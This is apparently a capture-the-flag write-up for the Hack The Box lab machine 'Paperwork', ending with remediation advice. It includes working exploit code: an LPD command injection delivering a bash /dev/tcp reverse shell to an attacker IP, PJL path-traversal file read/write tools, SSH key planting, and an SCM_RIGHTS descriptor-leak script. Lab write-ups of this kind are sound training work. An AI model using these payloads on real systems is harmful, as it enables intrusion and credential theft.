# Paperwork — HTB Writeup

**Difficulty:** Easy
**OS:** Linux
**Date:** July 12, 2026

---

## Summary

Paperwork is an easy-difficulty Linux machine that chains together several distinct weaknesses into a full compromise: source code review, OS command injection, PJL (Printer Job Language) abuse, arbitrary file read/write, SSH key injection, UNIX socket communication, file descriptor leakage via `SCM_RIGHTS`, and privilege escalation through insecure daemon design.

![cover image](images/paperwork/cover-image.png)


**High-level path:**

1. Nmap enumeration → SSH, Nginx, virtual host `paperwork.htb`
2. Web enumeration → an exposed application archive (`paperwork-archive-v1.02.zip`)
3. Source review of `server.py` → unsafe `subprocess.Popen(..., shell=True)`
4. RCE via the LPD (line printer daemon) service on port 1515 → shell as `lp`
5. Internal service discovery → printer service on loopback port 9100 speaking PJL
6. PJL directory traversal → arbitrary file read/write
7. Write an SSH public key into `archivist`'s `authorized_keys` → SSH access, **user flag**
8. Enumerate a root-owned daemon (`paperwork-daemon`) and its management UNIX socket
9. Trigger a file descriptor leak via `SCM_RIGHTS` → recover admin credentials
10. `su root` with recovered password → **root flag**


---

## 1. Reconnaissance

### Nmap Enumeration

```bash
nmap -sC -sV -oA nmap/Paperwork 10.129.36.72
```

![nmap results](images/paperwork/nmap-results.png)

Two open ports were identified:

| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH 10.0p2 (Ubuntu) |
| 80   | HTTP    | Nginx 1.28.0 (Ubuntu) |

The HTTP service redirected to `paperwork.htb`, indicating a virtual host was in use.

### Host Configuration

```bash
echo "10.129.36.72 paperwork.htb" | sudo tee -a /etc/hosts
```

![host config](images/paperwork/host-config.png)

This ensured all HTTP requests resolved to the correct vhost for further enumeration.

---

## 2. Web Enumeration

Browsing to `http://paperwork.htb` revealed an internal **document intake portal**. The page referenced and exposed an archive for download:

![web enumeration](images/paperwork/web-enum.png)

```
paperwork-archive-v1.02.zip
```

The archive was downloaded for offline analysis.

### Archive Extraction

```bash
unzip paperwork-archive-v1.02.zip
```

This produced a single file: **`server.py`** — the application's backend source code.

---

## 3. Source Code Analysis

Reviewing `server.py` revealed that it implements a minimal LPD (line printer daemon, RFC 1179) service. The critical flaw is in how it handles the print job name:

```python
subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

`job_name` is extracted from client-controlled input (a line in the submitted job beginning with `J`) and inserted directly into a shell command with `shell=True` and **no sanitization** — a textbook OS command injection.

A second, independent bug was present in the queue validation:

```python
if queue not in VALID_QUEUE:
```

Because `in` on a string checks for substring containment rather than exact match, this check can be trivially satisfied. The web portal's system configuration page confirmed the actual expected queue name, `archive_intake`, removing any need to rely on that bypass.

---

## 4. Exploiting the LPD Service (Initial Access)

A Python exploit was written to submit a crafted print job to port 1515, injecting a reverse shell payload into the `job_name` field.

```python
import socket

TARGET = "paperwork.htb"
PORT   = 1515
QUEUE  = "archive_intake"  # confirmed from the web page

LHOST = "10.10.14.215"     # attacker IP
LPORT = 4444

payload = f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'"
job_name = f"x'; {payload} ; echo '"
control_file = f"H kali\nP root\nJ {job_name}\n"
cf_bytes = control_file.encode()

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET, PORT))

s.send(b'\x02' + QUEUE.encode() + b'\n')
print("recvjob ack:", s.recv(1024))

cfname = "cfA001kali"
header = b'\x02' + f"{len(cf_bytes)} {cfname}\n".encode()
s.send(header)
print("header ack:", s.recv(1024))

s.send(cf_bytes)
s.send(b'\x00')
print("final:", s.recv(1024))
s.close()
```

**Execution:**

```bash
# Listener
nc -lvnp 4444

# Exploit
python3 exploit.py
```

**Result:**

```
connect to [10.10.14.215] from (UNKNOWN) [10.129.36.72] 53574
bash: cannot set terminal process group (984): Inappropriate ioctl for device
bash: no job control in this shell
lp@paperwork:/opt/LPDServer$
```

Command injection confirmed — initial shell obtained as **`lp`**.

---

## 5. Shell Stabilization

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Working directory confirmed as the LPD server's install path (containing `server.py`).
### Full TTY Upgrade

```
Ctrl + Z
```
```bash
stty raw -echo; fg
```
```bash
export TERM=xterm
```

This backgrounded the listener to set the local terminal to raw mode, then foregrounded it again for a fully interactive shell (history, tab-completion, correct terminal rendering).

---

## 6. Internal Service Enumeration

```bash
ss -tunlp
```

Findings:

- **1515/tcp** — the vulnerable LPD service (already exploited)
- **127.0.0.1:1337** — internal only
- **127.0.0.1:9100** — internal only (standard raw/JetDirect printer port)

### Verifying Port 9100

`nc` wasn't available on the target, so connectivity was tested with Python:

```bash
python3 -c 'import socket;s=socket.socket();s.connect(("127.0.0.1",9100));print("[+] Connected");s.close()'
```

Connection succeeded — port 9100 was live and worth investigating.

---

## 7. PJL Service Enumeration

Port 9100 was probed with a raw PJL directory-listing command:

```python
python3 - <<'PY'
import socket
s = socket.socket()
s.connect(("127.0.0.1", 9100))
cmd = b'\x1b%-12345X@PJL FSDIRLIST NAME="0:\\" ENTRY=1 COUNT=65535\n\x1b%-12345X'
s.send(cmd)
print(s.recv(4096).decode(errors="ignore"))
s.close()
PY
```

The response revealed a `logs` directory and a file named `jetdirect.py` — confirming the printer service exposes a **virtual filesystem** via PJL's `FS*` command family.

---

## 8. Arbitrary File Read via PJL (`read_pjl.py`)

A reusable utility was built around `@PJL FSUPLOAD`, using a directory-traversal payload (`0:/../../../../...`) to escape the virtual filesystem root:

```python
#!/usr/bin/env python3
import socket
import sys
import re

target = "127.0.0.1"
port = 9100
file_path = sys.argv[1]

pjl_path = f'0:/../../../../../../../../{file_path.lstrip("/")}'

s = socket.socket()
s.settimeout(10)
s.connect((target, port))

cmd = (
    f'\x1b%-12345X@PJL FSUPLOAD '
    f'NAME="{pjl_path}" SIZE=100000\n'
    f'\x1b%-12345X'
).encode()

s.sendall(cmd)

header = b""
while True:
    char = s.recv(1)
    if not char or char == b"\n":
        break
    header += char

header_text = header.decode(errors="ignore")
print(f"[*] Header: {header_text.strip()}")

if "FILEERROR" in header_text:
    print("[-] File not found or access denied")
    sys.exit(1)

match = re.search(r"SIZE=(\d+)", header_text)
if not match:
    print("[-] Could not determine file size")
    sys.exit(1)

size = int(match.group(1))
data = b""

while len(data) < size:
    chunk = s.recv(min(4096, size - len(data)))
    if not chunk:
        break
    data += chunk

s.close()
sys.stdout.buffer.write(data)
```

**Usage:**

```bash
python3 /tmp/read_pjl.py /etc/passwd
python3 /tmp/read_pjl.py /etc/passwd | grep archivist
python3 /tmp/read_pjl.py /home/archivist/.ssh/authorized_keys
```

`/etc/passwd` confirmed the `archivist` account. Its `authorized_keys` file existed but was empty — meaning it could be **written to** rather than only read, setting up the next stage.

---

## 9. Establishing SSH Access as `archivist`

### SSH Key Generation (attacker side)

```bash
ssh-keygen -t ed25519 -f archivist_key -N ""
```

### Transferring the Public Key to the Target

```bash
# Attacker
python3 -m http.server 8000
```
```bash
# Target
cd /tmp
wget http://10.10.14.215:8000/archivist_key.pub
```
```bash
cat /tmp/archivist_key.pub
```

Transfer verified against the local copy.

### Arbitrary File Write via PJL (`write_pjl.py`)

A second utility used `@PJL FSDOWNLOAD` (upload *to* the target) with the same traversal technique:

```python
#!/usr/bin/env python3
import socket
import sys

def write_file(remote_path, local_path):
    with open(local_path, "rb") as f:
        data = f.read()

    pjl_path = f'0:/../../../../../../../../{remote_path.lstrip("/")}'

    command = (
        f'\x1b%-12345X@PJL FSDOWNLOAD '
        f'NAME="{pjl_path}" SIZE={len(data)}\n'
    ).encode()

    s = socket.socket()
    s.settimeout(10)
    s.connect(("127.0.0.1", 9100))
    s.sendall(command)
    s.sendall(data)

    response = b""
    try:
        while True:
            chunk = s.recv(1024)
            if not chunk:
                break
            response += chunk
            if b"OK" in response or b"FILEERROR" in response:
                break
    except socket.timeout:
        pass
    finally:
        s.close()

    print(response.decode(errors="ignore"))

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} REMOTE_PATH LOCAL_FILE")
        sys.exit(1)
    write_file(sys.argv[1], sys.argv[2])
```

**Deploying the SSH key:**

```bash
chmod +x /tmp/write_pjl.py
python3 /tmp/write_pjl.py /home/archivist/.ssh/authorized_keys /tmp/archivist_key.pub
```

The service returned `OK`, and a follow-up read via `read_pjl.py` confirmed the key was written correctly.

### SSH Login

```bash
chmod 600 archivist_key
ssh -i archivist_key archivist@paperwork.htb
```

Access as **`archivist`** established without needing a password.

---

## 10. User Flag

```bash
id
hostname
dir
cat user.txt
```

`user.txt` retrieved from `archivist`'s home directory. ✅ **User flag captured.**

---

## 11. Privilege Escalation

### Process Enumeration

```bash
ps aux | grep paperwork
file /usr/bin/paperwork-daemon
head -40 /usr/bin/paperwork-daemon
```

A root-owned process, `paperwork-daemon`, stood out. Reviewing its logic showed it:

- Opens `/etc/paperwork/admin_pins.conf` as **root**
- Monitors `commands.log` for PJL keywords (`FSQUERY`, `FSUPLOAD`, `FSDOWNLOAD`)
- On detecting suspicious activity, calls `sendmsg()` with **`SCM_RIGHTS`** to pass open file descriptors — including the descriptor for the privileged config file — over a UNIX socket

This is a classic **file descriptor leak** vulnerability: passing privileged FDs to a socket that a lower-privileged process can connect to bypasses normal filesystem permission checks entirely, since the receiving process inherits the FD (and its already-open access mode) rather than having to open the file itself.

### UNIX Socket Enumeration

```bash
ls -la /run/paperwork/
ls -l /run/paperwork/mgmt.sock
```

The socket `mgmt.sock` was root-owned but **group `archivist`**, with permissions `srw-rw----` — meaning the compromised user could connect to it directly.

### File Descriptor Leak Exploit

```python
#!/usr/bin/env python3
import array
import os
import socket

SOCKET_PATH = "/run/paperwork/mgmt.sock"

sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
sock.connect(SOCKET_PATH)

print("[+] Connected to", SOCKET_PATH)

# Allocate enough ancillary space for several integer file descriptors.
fd_array = array.array("i")
ancillary_buffer = socket.CMSG_SPACE(8 * fd_array.itemsize)

message, ancillary_data, flags, address = sock.recvmsg(4096, ancillary_buffer)

print("[+] Message:", message.decode(errors="ignore"))

received_fds = []

for level, cmsg_type, cmsg_data in ancillary_data:
    if level == socket.SOL_SOCKET and cmsg_type == socket.SCM_RIGHTS:
        usable_length = len(cmsg_data) - (len(cmsg_data) % fd_array.itemsize)
        fds = array.array("i")
        fds.frombytes(cmsg_data[:usable_length])
        received_fds.extend(fds.tolist())

print("[+] Received descriptors:", received_fds)

for index, fd in enumerate(received_fds):
    try:
        os.lseek(fd, 0, os.SEEK_SET)
        content = os.read(fd, 8192)
        print(f"\n--- FD {index}: {fd} ---")
        print(content.decode(errors="ignore"))
    except Exception as error:
        print(f"[-] Could not read FD {fd}: {error}")
    finally:
        try:
            os.close(fd)
        except OSError:
            pass

sock.close()
```

**Deployment and execution:**

```bash
cd /tmp
chmod +x /tmp/exploit_fd_leak.py
python3 /tmp/exploit_fd_leak.py
```

Two descriptors were received:

1. The printer command log
2. **`/etc/paperwork/admin_pins.conf`** — despite being root-readable only on disk, its contents were exposed through the leaked FD

Recovered credential: **`ApparelMortuaryCedar22`**

### Triggering the Daemon's Forensic Response

The daemon only transfers FDs after detecting a monitored PJL keyword in `commands.log`, so this activity was deliberately simulated to trigger the leak:

```bash
ssh -i archivist_key archivist@paperwork.htb
echo "FSUPLOAD" >> /home/archivist/printer/logs/commands.log
```

This caused the daemon to flag the (fake) suspicious event and execute its forensic/alerting logic, which is what performs the `SCM_RIGHTS` transfer captured by the exploit above.

---

## 12. Root Flag

```bash
su root
id
whoami
cat /root/root.txt
```

The recovered password authenticated successfully as **root** (UID 0). ✅ **Root flag captured — machine owned.**

---

## Root Cause Summary

| Stage | Vulnerability | Root Cause |
|-------|---------------|------------|
| Initial access | OS Command Injection | `subprocess.Popen(f"...{job_name}...", shell=True)` with unsanitized client input |
| Initial access | Queue validation bypass | `queue not in VALID_QUEUE` uses substring containment instead of equality |
| Lateral/user | Arbitrary file read/write | PJL `FSUPLOAD`/`FSDOWNLOAD` accept unvalidated paths, allowing `../` traversal outside the virtual FS root |
| Privesc | Sensitive file descriptor leak | Root daemon passes an FD for a privileged config file over `SCM_RIGHTS` to a socket reachable by a lower-privileged group |
| Privesc | Weak secret storage | Admin credential stored in cleartext in a config file (`admin_pins.conf`) |

### Remediation Recommendations

- Never call `subprocess.Popen`/`os.system` with `shell=True` on user-controlled input; use `shell=False` with an argument list, or a safe templating/escaping library.
- Use `==` (or membership against a proper list/set) for queue-name validation, not substring `in` checks against a single string.
- Canonicalize and validate all file paths in `FSUPLOAD`/`FSDOWNLOAD` handlers against an allow-listed root directory (`os.path.realpath` + prefix check) to prevent traversal.
- Avoid passing privileged file descriptors over IPC sockets reachable by unprivileged/group-writable endpoints; if cross-process access is required, pass minimally-scoped, purpose-built data instead of raw FDs to sensitive files.
- Store credentials in a secrets manager or at minimum a properly permissioned, encrypted store — not plaintext config files opened by a root daemon and incidentally exposed via IPC.
